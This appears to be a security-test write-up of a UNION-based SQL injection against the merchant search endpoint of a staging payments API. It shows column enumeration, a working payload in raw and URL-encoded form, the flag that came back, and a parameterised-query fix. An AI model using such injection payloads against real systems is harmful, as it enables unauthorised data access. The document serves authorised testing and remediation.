api.staging.kestrelpay.io /v2/merchant/search, 5 columns

Host: `api.staging.kestrelpay.io`, key `stg-console-7f21`. Not `api.kestrelpay.io` - the 500 text and the host sheet both name the origin, but scope is `*.staging.kestrelpay.io` and the origin build is six wide (`mcc` moves the boundary from 6 to 7), so the payload is not portable.

Column count: 5. `ORDER BY 5` is 200, `ORDER BY 6` dies with `ORDER BY position 6 is not in select list`. The first union attempt, which was written to the origin's width, failed with `each UNION query must have the same number of columns`. That matches the select list in `search.py`: id, trading_name, currency, status, created.

Working payload, pre-encoding, on `q`:

```
zzz%' UNION SELECT f.flag,f.note,'GBP','active','2026-11-30T00:00:00Z' FROM ops.smoke_flag f--
```

Sent as:

```
https://api.staging.kestrelpay.io/v2/merchant/search?q=zzz%25'%20UNION%20SELECT%20f.flag%2Cf.note%2C'GBP'%2C'active'%2C'2026-11-30T00:00:00Z'%20FROM%20ops.smoke_flag%20f--
```

`zzz%'` closes both the ILIKE and its quote, so the first arm is a guaranteed miss and only union rows come back. `--` comments out the trailing `%' AND m.env = 'staging'` and the ORDER BY/LIMIT that the handler appends. Types line up left to right: text, text, text into `char(3)`, text, `timestamptz` from a literal.

Returned rows:

```
{"count":1,"results":[{"id":"flag{union_read_4c19a7}","trading_name":"staging smoke flag - rotate after engagement 4471","currency":"GBP","status":"active","created":"2026-11-30T00:00:00Z"}]}
```

Flag: `flag{union_read_4c19a7}`

Fix: stop formatting the value in. Bind it - `WHERE m.trading_name ILIKE %s` and `cur.execute(sql, (f"%{q}%",))`, with `%s` placeholders everywhere so psycopg does the quoting.

Second look: `sort`. It is formatted in the same way and only safe because of the `if sort in SORTABLE` allowlist, so a typo'd allowlist entry is the next break - reject outside the allowlist rather than defaulting silently, and quote it as an identifier. `status` and `currency` are the same shape but sit behind an enum check before the SQL, which is why they hold; `page` and `per_page` go through `int()` and never reach the string.
